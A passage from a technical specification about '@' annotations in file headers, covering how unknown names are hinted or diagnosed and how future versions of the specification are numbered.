specification's grammar and values, and the buttons of 8.19) in their first header, where an unknown name is
prose rather than a diagnostic, because such files routinely carry
other tools'
annotations; there it MAY hint a name one slip from one it reads (as
section 7 counts slips), offering the correction, and MAY hint a name
of this vocabulary that only an action reads (`@refresh`, `@dir`), as a
line such a file does not read, provided the hint is never a diagnostic
and leaves alone the names of the other vocabularies it knows. A future revision of this specification is intended to
host both vocabularies over ONE syntax; a vocabulary carried over this
syntax SHOULD keep the three commitments of section 1.

### 14.2 Versioning

- The `@` name space in headers is reserved by this specification.
  Implementations MUST diagnose unknown names (7) rather than ignore
  them; authors therefore cannot rely on private annotations passing in
  silence, and future revisions can add names without changing the
  meaning of existing files.
- A future revision that changes the meaning of an existing annotation,
  value grammar or default is a new major version of this specification.
  Additions of new annotations, new placeholders and new diagnostics are
  minor revisions.
